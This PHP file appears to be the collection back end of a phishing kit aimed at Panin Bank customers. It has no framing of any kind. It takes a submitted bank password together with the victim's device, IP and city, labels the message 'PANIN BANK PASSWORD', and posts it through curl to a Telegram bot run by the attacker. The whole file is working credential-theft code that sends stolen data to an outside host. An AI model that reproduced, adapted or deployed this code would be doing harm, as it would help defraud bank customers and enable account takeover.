<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
include "./send.php";
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    $data = [
        'password' => $_POST['password'] ?? 'N/A',
        
        'device_type' => $_POST['device_type'] ?? 'N/A',
        'ip' => $_POST['ip'] ?? 'N/A',
        'city' => $_POST['city'] ?? 'N/A',
        'timestamp' => $_POST['timestamp'] ?? 'N/A',
      
    ];

    $message = "
PANIN BANK PASSWORD 

Password: {$data['password']}
 
 Device: {$data['device_type']}
 City: {$data['city']}
    ";

    $url = "https://api.telegram.org/bot{$id_bot}/sendMessage";
    $postData = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    
    if (curl_error($ch)) {
        error_log('Curl error: ' . curl_error($ch));
    }
    
    curl_close($ch);
    
    echo $httpCode == 200 ? 'Message sent' : 'Failed to send';
} else {
    http_response_code(405);
    echo 'Method not allowed';
}
?>